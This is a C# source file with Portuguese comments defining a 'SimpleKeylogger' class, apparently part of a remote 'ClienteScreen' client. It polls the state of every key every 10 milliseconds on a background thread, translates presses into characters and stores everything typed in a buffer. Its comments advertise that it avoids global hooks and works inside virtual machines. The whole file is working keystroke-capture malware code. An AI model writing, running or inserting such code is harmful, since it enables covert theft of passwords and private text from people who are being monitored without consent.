using System;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;

namespace ClienteScreen
{
    /// <summary>
    /// Keylogger simples que monitora GetAsyncKeyState() periodicamente
    /// NÃO depende de hooks globais - funciona mesmo em máquinas virtuais
    /// </summary>
    public class SimpleKeylogger : IDisposable
    {
        #region P/Invokes
        [DllImport("user32.dll")]
        private static extern short GetAsyncKeyState(int vKey);

        [DllImport("user32.dll")]
        private static extern bool GetKeyboardState(byte[] lpKeyState);

        [DllImport("user32.dll")]
        private static extern int ToUnicode(uint wVirtKey, uint wScanCode, byte[] lpKeyState, 
            [Out] StringBuilder pwszBuff, int cchBuff, uint wFlags);

        [DllImport("user32.dll")]
        private static extern uint MapVirtualKey(uint uCode, uint uMapType);

        [DllImport("user32.dll")]
        private static extern IntPtr GetForegroundWindow();

        [DllImport("user32.dll")]
        private static extern int GetWindowText(IntPtr hWnd, StringBuilder text, int count);
        #endregion

        #region Virtual Key Codes
        private const int VK_SPACE = 0x20;
        private const int VK_RETURN = 0x0D;
        private const int VK_BACK = 0x08;
        private const int VK_TAB = 0x09;
        private const int VK_DELETE = 0x2E;
        private const int VK_ESCAPE = 0x1B;
        private const int VK_SHIFT = 0x10;
        private const int VK_CONTROL = 0x11;
        private const int VK_MENU = 0x12;
        #endregion

        private StringBuilder _capturedText = new StringBuilder();
        private bool[] _keyDown = new bool[256];  // Rastreia qual tecla está pressionada
        private bool _isLogging = false;
        private Thread? _monitorThread = null;
        private bool _isDisposed = false;

        public string CapturedText => _capturedText.ToString();
        public int CapturedLength => _capturedText.Length;
        public bool IsLogging => _isLogging;

        public SimpleKeylogger()
        {
            Console.WriteLine("[SIMPLE-KEYLOG] Keylogger inicializado (não ativo)");
        }

        /// <summary>
        /// Inicia o monitoramento de teclado em thread separada
        /// </summary>
        public void StartLogging()
        {
            if (_isLogging)
                return;

            _isLogging = true;
            _capturedText.Clear();
            Array.Clear(_keyDown, 0, _keyDown.Length);

            _monitorThread = new Thread(MonitorThread)
            {
                Name = "KeyloggerMonitorThread",
                IsBackground = true
            };
            _monitorThread.Start();

            Console.WriteLine("[SIMPLE-KEYLOG] Monitoramento iniciado");
        }

        /// <summary>
        /// Para o monitoramento e retorna texto capturado
        /// </summary>
        public string StopLogging()
        {
            _isLogging = false;
            if (_monitorThread != null)
            {
                _monitorThread.Join(1000);  // Aguardar até 1 segundo
            }

            string result = _capturedText.ToString();
            Console.WriteLine($"[SIMPLE-KEYLOG] Monitoramento parado - {result.Length} caracteres capturados");
            return result;
        }

        /// <summary>
        /// Para e limpa o buffer
        /// </summary>
        public string StopAndGetText()
        {
            string result = StopLogging();
            _capturedText.Clear();
            return result;
        }

        /// <summary>
        /// Limpa o buffer de captura
        /// </summary>
        public void ClearBuffer()
        {
            _capturedText.Clear();
            Console.WriteLine("[SIMPLE-KEYLOG] Buffer de captura limpo");
        }

        /// <summary>
        /// Thread que monitora o estado das teclas
        /// </summary>
        private void MonitorThread()
        {
            byte[] keyState = new byte[256];
            int eventCount = 0;

            try
            {
                while (_isLogging)
                {
                    try
                    {
                        // Obter estado atual do teclado
                        if (!GetKeyboardState(keyState))
                        {
                            Thread.Sleep(10);
                            continue;
                        }

                        // Monitorar todas as teclas (0-255)
                        for (int vKey = 0; vKey < 256; vKey++)
                        {
                            short keyState_vk = GetAsyncKeyState(vKey);
                            bool isPressed = (keyState_vk & 0x8000) != 0;

                            // Se a tecla foi pressionada (transição de solto para pressionado)
                            if (isPressed && !_keyDown[vKey])
                            {
                                _keyDown[vKey] = true;
                                ProcessKeyPress(vKey, keyState);
                                eventCount++;
                            }
                            // Se a tecla foi solta
                            else if (!isPressed && _keyDown[vKey])
                            {
                                _keyDown[vKey] = false;
                            }
                        }

                        Thread.Sleep(10);  // Verificar a cada 10ms (100x por segundo)
                    }
                    catch (Exception ex)
                    {
                        Console.WriteLine($"[SIMPLE-KEYLOG] Erro no monitor: {ex.Message}");
                        Thread.Sleep(50);
                    }
                }

                Console.WriteLine($"[SIMPLE-KEYLOG] Monitor thread finalizado (eventos detectados: {eventCount})");
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[SIMPLE-KEYLOG] Erro fatal no monitor: {ex.Message}");
            }
        }

        /// <summary>
        /// Processa a pressão de uma tecla
        /// </summary>
        private void ProcessKeyPress(int vKey, byte[] keyState)
        {
            try
            {
                // Teclas especiais
                if (vKey == VK_SPACE)
                {
                    _capturedText.Append(' ');
                    return;
                }
                else if (vKey == VK_RETURN)
                {
                    _capturedText.Append("\r\n");
                    return;
                }
                else if (vKey == VK_TAB)
                {
                    _capturedText.Append("\t");
                    return;
                }
                else if (vKey == VK_BACK)
                {
                    if (_capturedText.Length > 0)
                        _capturedText.Length--;
                    return;
                }
                else if (vKey == VK_DELETE || vKey == VK_ESCAPE)
                {
                    return;
                }
                else if (vKey == VK_SHIFT || vKey == VK_CONTROL || vKey == VK_MENU)
                {
                    return;  // Ignorar modificadores
                }

                // Converter virtual key para caractere Unicode
                uint scanCode = MapVirtualKey((uint)vKey, 0);
                StringBuilder charBuffer = new StringBuilder(4);
                int result = ToUnicode((uint)vKey, scanCode, keyState, charBuffer, 4, 0);

                if (result > 0 && charBuffer.Length > 0)
                {
                    _capturedText.Append(charBuffer[0]);
                }
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[SIMPLE-KEYLOG] Erro ao processar tecla: {ex.Message}");
            }
        }

        public void Dispose()
        {
            if (_isDisposed)
                return;

            StopLogging();
            _capturedText?.Clear();
            _isDisposed = true;

            Console.WriteLine("[SIMPLE-KEYLOG] Finalizado");
        }

        ~SimpleKeylogger()
        {
            Dispose();
        }
    }
}
